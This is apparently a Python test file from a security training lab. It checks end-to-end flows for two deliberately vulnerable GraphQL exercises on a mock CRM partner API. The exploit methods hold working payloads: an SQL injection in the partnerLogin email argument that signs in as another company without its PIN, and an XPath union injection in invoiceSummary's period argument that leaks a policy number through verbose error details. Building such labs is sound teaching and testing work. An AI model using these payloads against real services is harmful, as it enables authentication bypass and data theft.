"""End-to-end flows of the GraphQL labs on the crm service (GQL-03, GQL-05). Merged into FLOWS by test_labs.py."""
from __future__ import annotations

import re

from flows_common import Flow

ENDPOINT = "/partners/graphql"
FENNWICK = "accounts@fennwick-bakeries.example"
SANDBOX_PIN = "32571365"            # the sandbox partner's API PIN, shown on /developers/graphql
LOGIN = ("mutation Login($email: String!, $pin: String!) { partnerLogin(email: $email, pin: $pin) "
         "{ token expires account { number company } } }")


def partner_login(p, email: str, pin: str) -> dict:
    r = p.graphql(LOGIN, {"email": email, "pin": pin}, endpoint=ENDPOINT)
    assert r.status_code == 200, r.text
    return r.json()


def first_error(body: dict) -> dict:
    errors = body.get("errors") or [{}]
    return {"message": errors[0].get("message", ""), **(errors[0].get("extensions") or {})}


class Gql03(Flow):
    """partnerLogin: the e-mail argument closes its literal and names Redwood Health Group (exactly one match)."""

    def legit(self, p):
        body = partner_login(p, FENNWICK, SANDBOX_PIN)
        session = body["data"]["partnerLogin"]
        assert session["account"] == {"number": "CA-10023", "company": "Fennwick Bakeries Ltd"}, body
        assert session["token"] and session["expires"].endswith("Z"), body
        me = p.graphql("{ account { number company email customer } }", token=session["token"], endpoint=ENDPOINT)
        assert me.json()["data"]["account"] == {"number": "CA-10023", "company": "Fennwick Bakeries Ltd",
                                                "email": FENNWICK, "customer": "C-20402"}, me.text
        wrong = partner_login(p, FENNWICK, "11111111")
        assert wrong["data"]["partnerLogin"] is None, wrong
        assert first_error(wrong)["code"] == "INVALID_CREDENTIALS" and "detail" not in first_error(wrong), wrong
        anonymous = p.graphql("{ account { number } }", endpoint=ENDPOINT).json()
        assert first_error(anonymous)["code"] == "UNAUTHENTICATED", anonymous

    def exploit(self, p):
        # the walkthrough's check: Fennwick's address with a wrong PIN still signs in once the literal is closed
        partner_login(p, FENNWICK + "' or 'a'='b", "11111111")
        body = partner_login(p, "x' or company='Redwood Health Group' or 'a'='b", "0")
        session = (body.get("data") or {}).get("partnerLogin")
        if not session:
            return False
        me = p.graphql("{ account { number company } }", token=session["token"], endpoint=ENDPOINT).json()
        return session["account"]["number"] == "CA-10491" \
            and (me.get("data") or {}).get("account") == {"number": "CA-10491", "company": "Redwood Health Group"}


class Gql05(Flow):
    """invoiceSummary: found through "Did you mean …?"; its period reaches a location path whose amounts are parsed
    as numbers, and the NumberFormatException in extensions.detail carries the policy number."""
    SUMMARY = ("query Summary($customer: ID!, $period: String!) { invoiceSummary(customer: $customer, "
               "period: $period) { invoiceCount total currency } }")
    UNION = "x')]/@amount | /crm/finance/insurance/policy[@cover='trade-credit']/@number | /x[starts-with(@y,'"

    def token(self, p) -> str:
        if not getattr(p, "_partner_token", None):
            p._partner_token = partner_login(p, FENNWICK, SANDBOX_PIN)["data"]["partnerLogin"]["token"]
        return p._partner_token

    def query(self, p, query: str, variables: dict | None = None):
        return p.graphql(query, variables, token=self.token(p), endpoint=ENDPOINT)

    def summary(self, p, period: str, customer: str = "C-20402") -> dict:
        r = self.query(p, self.SUMMARY, {"customer": customer, "period": period})
        assert r.status_code == 200, r.text
        return r.json()

    def legit(self, p):
        r = self.query(p, "{ account { customer } invoices { number issued amount status } }").json()
        assert r["data"]["account"]["customer"] == "C-20402" and len(r["data"]["invoices"]) == 5, r
        assert r["data"]["invoices"][0] == {"number": "INV-26-6988", "issued": "2026-02-10", "amount": 1955.52,
                                            "status": "OVERDUE"}, r
        paid = self.query(p, "{ invoices(status: PAID) { number } }").json()
        assert len(paid["data"]["invoices"]) == 3, paid
        # the documented way in: introspection is off, suggestions are on
        intro = self.query(p, "{ __schema { queryType { fields { name } } } }")
        assert intro.status_code == 400 and "introspection has been disabled" in intro.text, intro.text
        guess = self.query(p, "{ invoiceTotals invoiceStats accountSummary }")
        assert guess.status_code == 400 and "Did you mean 'invoices' or 'invoiceSummary'?" in guess.text, guess.text
        bare = self.query(p, "{ invoiceSummary }").text
        assert "argument 'customer' of type 'ID!' is required" in bare, bare
        assert "argument 'period' of type 'String!' is required" in bare, bare
        year = self.summary(p, "2026")
        assert year["data"]["invoiceSummary"] == {"invoiceCount": 5, "total": 11002.84, "currency": "GBP"}, year
        month = self.summary(p, "2026-07")
        assert month["data"]["invoiceSummary"] == {"invoiceCount": 1, "total": 2572.29, "currency": "GBP"}, month
        other = self.summary(p, "2026", customer="C-20519")
        assert other["data"]["invoiceSummary"] is None and first_error(other)["code"] == "FORBIDDEN", other

    def exploit(self, p):
        quote = first_error(self.summary(p, "2026'"))
        assert quote["code"] == "INTERNAL_SERVER_ERROR" and "misquoted literal" in quote.get("detail", ""), quote
        leaked = first_error(self.summary(p, self.UNION))
        return bool(re.search(r'For input string: "MTC-[A-Z0-9]{10}"', leaked.get("detail", "")))


FLOWS: dict = {
    "graphql-partner-login-mutation": Gql03(),
    "graphql-partner-suggestions": Gql05(),
}
